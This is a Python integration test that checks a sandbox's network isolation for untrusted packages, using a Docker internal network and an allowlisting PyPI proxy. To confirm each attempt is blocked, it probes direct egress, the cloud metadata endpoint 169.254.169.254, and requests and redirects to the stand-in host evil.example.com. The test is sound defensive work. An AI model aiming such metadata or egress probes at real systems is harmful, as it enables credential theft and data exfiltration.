#!/usr/bin/env python3
"""Adversarial integration test for Layer B network-layer egress isolation.

Proves that an untrusted package container attached to an `--internal` Docker
network with `--dns=127.0.0.1`:
1. Cannot open direct TCP sockets to external IPs (1.1.1.1:80).
2. Cannot open direct TCP sockets to cloud metadata (169.254.169.254:80).
3. Cannot bypass proxy env vars via direct HTTP (http://example.com).
4. Receives HTTP 403 from the Layer B proxy for non-PyPI hosts (http://evil.example.com).
5. Receives HTTP 403 from the Layer B proxy for HTTPS CONNECT tunnels.
6. Cannot follow HTTP 301/302 redirects (2nd hop) to evil.example.com or 169.254.169.254.
7. Can reach allowlisted PyPI /simple/pip/ through the Layer B proxy (HTTP 200).
8. Reports IPv6 and host-gateway probes honestly using PASS / FAIL / NOT_SUPPORTED /
   INCONCLUSIVE (CONNECTION_REFUSED on gateway port 80 is INCONCLUSIVE, never PASS).
"""
from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys
import tempfile
import time
import urllib.parse
import uuid
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from stage2_framework.proxy_audit import (
    clear_active_context,
    create_execution_audit_log,
    make_execution_context,
    new_execution_id,
    read_proxy_audit_for_execution,
    write_active_context,
)


def classify_gateway_probe_outcome(connected: bool, exc: BaseException | None = None) -> tuple[str, str]:
    """Classify host-gateway probe outcome without treating CONNECTION_REFUSED as PASS."""
    if connected:
        return "FAIL", "connected"
    if exc is None:
        return "NOT_SUPPORTED", "no_default_gateway"
    if isinstance(exc, ConnectionRefusedError):
        return "INCONCLUSIVE", "connection_refused"
    if isinstance(exc, (TimeoutError,)):
        return "PASS", "timeout_or_firewall_drop"
    msg = repr(exc).lower()
    if "refused" in msg:
        return "INCONCLUSIVE", "connection_refused"
    if "timed out" in msg:
        return "PASS", "timeout_or_firewall_drop"
    if "unreachable" in msg or "network is unreachable" in msg or "no route" in msg:
        return "PASS", "network_unreachable_or_blocked"
    return "INCONCLUSIVE", "other_os_error"


def verify_isolation_against_proxy(
    container_cli: str,
    image_ref: str,
    internal_network: str,
    proxy_url: str,
    audit_log_path: Path,
    skip_upstream_pypi: bool = False,
    context_file: Path | None = None,
    audit_dir: Path | None = None,
) -> dict[str, Any]:
    """Run adversarial network probes from inside a hardened container on `internal_network`."""
    parsed = urllib.parse.urlsplit(proxy_url)
    proxy_host = parsed.hostname or ""
    proxy_port = parsed.port or 18080
    proxy_origin = f"{parsed.scheme}://{parsed.netloc}"

    probe_script = f"""
import http.server, json, socket, sys, threading, urllib.error, urllib.parse, urllib.request

def classify_net_err(exc):
    if isinstance(exc, ConnectionRefusedError):
        return "connection_refused"
    if isinstance(exc, (TimeoutError, socket.timeout)):
        return "timeout_or_firewall_drop"
    if isinstance(exc, urllib.error.URLError):
        return classify_net_err(exc.reason) if isinstance(exc.reason, Exception) else "url_error"
    msg = repr(exc).lower()
    if "timed out" in msg:
        return "timeout_or_firewall_drop"
    if "refused" in msg:
        return "connection_refused"
    if "unreachable" in msg or "network is unreachable" in msg or "no route" in msg:
        return "network_unreachable_or_blocked"
    return "other_os_error"

results = {{}}

# 1. Direct TCP to external IP (must fail)
try:
    with socket.create_connection(("1.1.1.1", 80), timeout=3):
        results["direct_tcp_internet_blocked"] = False
        results["ipv4_status"] = "FAIL"
except OSError as exc:
    results["direct_tcp_internet_blocked"] = True
    results["ipv4_status"] = "PASS"
    results["ipv4_block_mechanism"] = classify_net_err(exc)
    results["direct_tcp_internet_err"] = repr(exc)

# 2. Direct TCP to cloud metadata endpoint (must fail)
try:
    with socket.create_connection(("169.254.169.254", 80), timeout=3):
        results["direct_tcp_metadata_blocked"] = False
        results["metadata_status"] = "FAIL"
except OSError as exc:
    results["direct_tcp_metadata_blocked"] = True
    results["metadata_status"] = "PASS"
    results["metadata_block_mechanism"] = classify_net_err(exc)
    results["direct_tcp_metadata_err"] = repr(exc)

# 3. Direct HTTP ignoring proxy env vars (must fail)
try:
    no_proxy_opener = urllib.request.build_opener(urllib.request.ProxyHandler({{}}))
    no_proxy_opener.open("http://example.com/", timeout=3)
    results["direct_http_ignoring_proxy_blocked"] = False
except Exception as exc:
    results["direct_http_ignoring_proxy_blocked"] = True
    results["direct_http_ignoring_proxy_err"] = repr(exc)
    results["direct_http_block_mechanism"] = classify_net_err(exc)

# 4. Non-PyPI HTTP through proxy (must return 403)
try:
    proxy_opener = urllib.request.build_opener(urllib.request.ProxyHandler({{"http": {proxy_origin!r}}}))
    proxy_opener.open("http://evil.example.com/secret.whl", timeout=5)
    results["proxy_non_pypi_http_blocked_403"] = False
    results["http_proxy_status"] = "FAIL"
except urllib.error.HTTPError as exc:
    ok = (exc.code == 403)
    results["proxy_non_pypi_http_blocked_403"] = ok
    results["proxy_non_pypi_http_code"] = exc.code
    results["http_proxy_status"] = "PASS" if ok else "FAIL"
except Exception as exc:
    results["proxy_non_pypi_http_blocked_403"] = False
    results["http_proxy_status"] = "FAIL"
    results["proxy_non_pypi_http_err"] = repr(exc)

# 5. HTTPS CONNECT tunnel through proxy (must return 403)
try:
    with socket.create_connection(({proxy_host!r}, {proxy_port}), timeout=5) as s:
        s.sendall(b"CONNECT example.com:443 HTTP/1.1\\r\\nHost: example.com:443\\r\\n\\r\\n")
        resp = s.recv(512).decode("latin1", errors="replace")
    ok = ("403" in resp.splitlines()[0]) if resp else False
    results["proxy_connect_tunnel_blocked_403"] = ok
    results["proxy_connect_status_line"] = resp.splitlines()[0] if resp else ""
    results["https_connect_status"] = "PASS" if ok else "FAIL"
except Exception as exc:
    results["proxy_connect_tunnel_blocked_403"] = False
    results["https_connect_status"] = "FAIL"
    results["proxy_connect_err"] = repr(exc)

# 6. HTTP 301/302 Redirect second-hop probes (evil.example.com & 169.254.169.254)
class _LocalRedirectHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *args):
        return
    def do_GET(self):
        if self.path == "/redir-evil-302":
            self.send_response(302)
            self.send_header("Location", "http://evil.example.com/redir-payload.whl")
            self.end_headers()
        elif self.path == "/redir-metadata-302":
            self.send_response(302)
            self.send_header("Location", "http://169.254.169.254/latest/meta-data/")
            self.end_headers()
        elif self.path == "/redir-https-evil-301":
            self.send_response(301)
            self.send_header("Location", "https://evil.example.com/secret.whl")
            self.end_headers()
        else:
            self.send_response(404)
            self.end_headers()

class _Hop1BypassLocalProxyHandler(urllib.request.ProxyHandler):
    def __init__(self, proxy_url):
        super().__init__({{"http": proxy_url, "https": proxy_url}})
    def proxy_open(self, req, proxy, type):
        if urllib.parse.urlsplit(req.full_url).hostname == "127.0.0.1":
            return None
        return super().proxy_open(req, proxy, type)

redir_srv = http.server.HTTPServer(("127.0.0.1", 0), _LocalRedirectHandler)
redir_port = redir_srv.server_address[1]
redir_th = threading.Thread(target=redir_srv.serve_forever, daemon=True)
redir_th.start()
try:
    redir_opener = urllib.request.build_opener(
        _Hop1BypassLocalProxyHandler({proxy_origin!r}),
        urllib.request.HTTPRedirectHandler(),
    )
    for key, path in (
        ("http_redirect_evil_blocked_403", "/redir-evil-302"),
        ("http_redirect_metadata_blocked_403", "/redir-metadata-302"),
        ("http_redirect_https_evil_blocked", "/redir-https-evil-301"),
    ):
        try:
            redir_opener.open(f"http://127.0.0.1:{{redir_port}}{{path}}", timeout=5)
            results[key] = False
        except urllib.error.HTTPError as exc:
            results[key] = (exc.code == 403)
            results[key + "_code"] = exc.code
        except Exception as exc:
            results[key] = ("403" in repr(exc) or "forbidden" in repr(exc).lower())
            results[key + "_err"] = repr(exc)

    no_proxy_redir = urllib.request.build_opener(urllib.request.ProxyHandler({{}}), urllib.request.HTTPRedirectHandler())
    try:
        no_proxy_redir.open(f"http://127.0.0.1:{{redir_port}}/redir-metadata-302", timeout=3)
        results["direct_redirect_metadata_blocked"] = False
    except Exception as exc:
        results["direct_redirect_metadata_blocked"] = True
        results["direct_redirect_metadata_mechanism"] = classify_net_err(exc)
finally:
    redir_srv.shutdown()
    redir_srv.server_close()

results["http_redirect_status"] = (
    "PASS"
    if (
        results.get("http_redirect_evil_blocked_403")
        and results.get("http_redirect_metadata_blocked_403")
        and results.get("http_redirect_https_evil_blocked")
        and results.get("direct_redirect_metadata_blocked")
    )
    else "FAIL"
)

# 7. Allowlisted PyPI /simple/pip/ through proxy (must return 200 unless skipped)
if {str(skip_upstream_pypi)}:
    results["proxy_pypi_allowlist_succeeds_200"] = True
    results["proxy_pypi_skipped"] = True
else:
    try:
        with urllib.request.urlopen(f"{proxy_origin}/simple/pip/", timeout=15) as resp:
            results["proxy_pypi_allowlist_succeeds_200"] = (resp.status == 200)
            results["proxy_pypi_status"] = resp.status
    except Exception as exc:
        results["proxy_pypi_allowlist_succeeds_200"] = False
        results["proxy_pypi_err"] = repr(exc)

# 8. IPv6 external direct TCP
results["ipv6_status"] = "NOT_SUPPORTED"
results["direct_tcp_ipv6_internet_blocked"] = None
try:
    socket.getaddrinfo("2001:4860:4860::8888", 80, socket.AF_INET6, socket.SOCK_STREAM)
except OSError as exc:
    results["ipv6_status"] = "NOT_SUPPORTED"
    results["ipv6_err"] = repr(exc)
else:
    try:
        with socket.create_connection(("2001:4860:4860::8888", 80), timeout=3):
            results["direct_tcp_ipv6_internet_blocked"] = False
            results["ipv6_status"] = "FAIL"
    except OSError as exc:
        results["direct_tcp_ipv6_internet_blocked"] = True
        results["ipv6_status"] = "PASS"
        results["ipv6_block_mechanism"] = classify_net_err(exc)
        results["ipv6_err"] = repr(exc)

# 9. Default gateway discovery + host-gateway direct TCP
results["gateway_status"] = "NOT_SUPPORTED"
results["default_gateway"] = None
results["direct_tcp_gateway_blocked"] = None
try:
    with open("/proc/net/route", "r", encoding="utf-8") as rf:
        for line in rf:
            parts = line.strip().split()
            if len(parts) >= 3 and parts[1] == "00000000":
                gw_hex = parts[2]
                results["default_gateway"] = ".".join(
                    str(int(gw_hex[i:i+2], 16)) for i in (6, 4, 2, 0)
                )
                break
except OSError as exc:
    results["gateway_err"] = repr(exc)
if results["default_gateway"]:
    try:
        with socket.create_connection((results["default_gateway"], 80), timeout=3):
            results["direct_tcp_gateway_blocked"] = False
            results["gateway_status"] = "FAIL"
    except OSError as exc:
        mech = classify_net_err(exc)
        results["gateway_block_mechanism"] = mech
        results["gateway_err"] = repr(exc)
        results["direct_tcp_gateway_blocked"] = True
        if mech == "connection_refused":
            results["gateway_status"] = "INCONCLUSIVE"
        elif mech in ("timeout_or_firewall_drop", "network_unreachable_or_blocked"):
            results["gateway_status"] = "PASS"
        else:
            results["gateway_status"] = "INCONCLUSIVE"

print(json.dumps(results))
"""

    exec_id = new_execution_id()
    resolved_audit_dir = (audit_dir or audit_log_path.parent).resolve()
    exec_log_path = create_execution_audit_log(resolved_audit_dir, exec_id)
    ctx = make_execution_context(
        run_id="preflight_network_isolation",
        target_id="network_isolation_probe",
        python_version="probe",
        stage="preflight",
        execution_id=exec_id,
    )
    if context_file is not None:
        write_active_context(context_file, ctx)

    cmd = [
        container_cli, "run", "--rm",
        "--user=65534:65534",
        "--cap-drop=ALL",
        "--security-opt=no-new-privileges",
        "--read-only",
        "--tmpfs=/tmp:rw,nosuid,nodev,size=64m",
        f"--network={internal_network}",
        "--dns=127.0.0.1",
        image_ref,
        "python", "-c", probe_script,
    ]
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=60, check=False)
    finally:
        if context_file is not None:
            clear_active_context(context_file)

    if proc.returncode != 0:
        raise RuntimeError(f"Network isolation probe container failed (rc={proc.returncode}): {proc.stderr}")

    probe_results = json.loads(proc.stdout.strip().splitlines()[-1])

    audit_res = read_proxy_audit_for_execution(
        exec_log_path,
        ctx,
        only_action="network_denied",
        unassociated_log_path=resolved_audit_dir / "unassociated_events.jsonl",
    )
    denied_hosts = {e.get("host") for e in audit_res.matched_events}
    probe_results["audit_status"] = audit_res.status
    probe_results["audit_logged_evil_host"] = "evil.example.com" in denied_hosts
    probe_results["audit_logged_connect_host"] = "example.com" in denied_hosts
    probe_results["audit_logged_metadata_redirect"] = "169.254.169.254" in denied_hosts

    required_true = [
        "direct_tcp_internet_blocked",
        "direct_tcp_metadata_blocked",
        "direct_http_ignoring_proxy_blocked",
        "proxy_non_pypi_http_blocked_403",
        "proxy_connect_tunnel_blocked_403",
        "http_redirect_evil_blocked_403",
        "http_redirect_metadata_blocked_403",
        "http_redirect_https_evil_blocked",
        "direct_redirect_metadata_blocked",
        "proxy_pypi_allowlist_succeeds_200",
        "audit_logged_evil_host",
        "audit_logged_connect_host",
        "audit_logged_metadata_redirect",
    ]
    probe_results["ipv6_isolation_proven"] = probe_results.get("ipv6_status") == "PASS"
    probe_results["gateway_isolation_proven"] = probe_results.get("gateway_status") == "PASS"
    core_passed = all(bool(probe_results.get(k)) for k in required_true) and (audit_res.status == "ok")
    no_hard_fail = (
        probe_results.get("ipv6_status") != "FAIL"
        and probe_results.get("gateway_status") != "FAIL"
    )
    probe_results["all_passed"] = core_passed and no_hard_fail
    probe_results["status_summary"] = {
        "ipv4": probe_results.get("ipv4_status", "NOT_TESTED"),
        "ipv6": probe_results.get("ipv6_status", "NOT_TESTED"),
        "host_gateway": probe_results.get("gateway_status", "NOT_TESTED"),
        "http_proxy": probe_results.get("http_proxy_status", "NOT_TESTED"),
        "https_connect": probe_results.get("https_connect_status", "NOT_TESTED"),
        "http_redirect": probe_results.get("http_redirect_status", "NOT_TESTED"),
    }
    return probe_results


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--container-cli", default="docker")
    ap.add_argument("--image", default="python:3.12-slim")
    ap.add_argument("--output", type=Path, default=None)
    args = ap.parse_args()

    src_dir = Path(__file__).resolve().parents[1] / "src"
    suffix = uuid.uuid4().hex[:8]
    net_name = f"stage2_iso_test_{suffix}"
    proxy_name = f"stage2_iso_proxy_{suffix}"

    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as td:
        td_path = Path(td)
        cache_dir = td_path / "cache"
        audit_dir = td_path / "audit"
        cache_dir.mkdir(parents=True, exist_ok=True)
        audit_dir.mkdir(parents=True, exist_ok=True)
        cache_dir.chmod(0o777)
        audit_dir.chmod(0o777)

        subprocess.run([args.container_cli, "network", "create", "--driver", "bridge", "--internal", net_name], check=True)
        try:
            subprocess.run(
                [
                    args.container_cli, "run", "-d", "--name", proxy_name, "--user", f"{os.getuid()}:{os.getgid()}",
                    "-v", f"{src_dir}:/app/src:ro",
                    "-v", f"{cache_dir}:/cache:rw",
                    "-v", f"{audit_dir}:/audit:rw",
                    "-e", "PYTHONPATH=/app/src",
                    args.image,
                    "python", "-m", "stage2_framework.layer_b_proxy",
                    "--cache-dir", "/cache",
                    "--audit-log", "/audit/proxy_audit.jsonl",
                    "--audit-dir", "/audit",
                    "--context-file", "/audit/active_context.json",
                    "--host", "0.0.0.0",
                    "--port", "18080",
                ],
                check=True,
            )
            subprocess.run([args.container_cli, "network", "connect", net_name, proxy_name], check=True)
            proxy_ip = subprocess.check_output(
                [
                    args.container_cli, "inspect",
                    "-f", f"{{{{(index .NetworkSettings.Networks \"{net_name}\").IPAddress}}}}",
                    proxy_name,
                ],
                text=True,
            ).strip()
            time.sleep(1.0)
            report = verify_isolation_against_proxy(
                container_cli=args.container_cli,
                image_ref=args.image,
                internal_network=net_name,
                proxy_url=f"http://{proxy_ip}:18080/simple/",
                audit_log_path=audit_dir / "proxy_audit.jsonl",
                context_file=audit_dir / "active_context.json",
                audit_dir=audit_dir,
            )
        finally:
            subprocess.run([args.container_cli, "rm", "-f", proxy_name], check=False, capture_output=True)
            subprocess.run([args.container_cli, "network", "rm", net_name], check=False, capture_output=True)

    payload = json.dumps(report, indent=2)
    print(payload)
    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(payload + "\n", encoding="utf-8")
    return 0 if report.get("all_passed") else 1


if __name__ == "__main__":
    raise SystemExit(main())
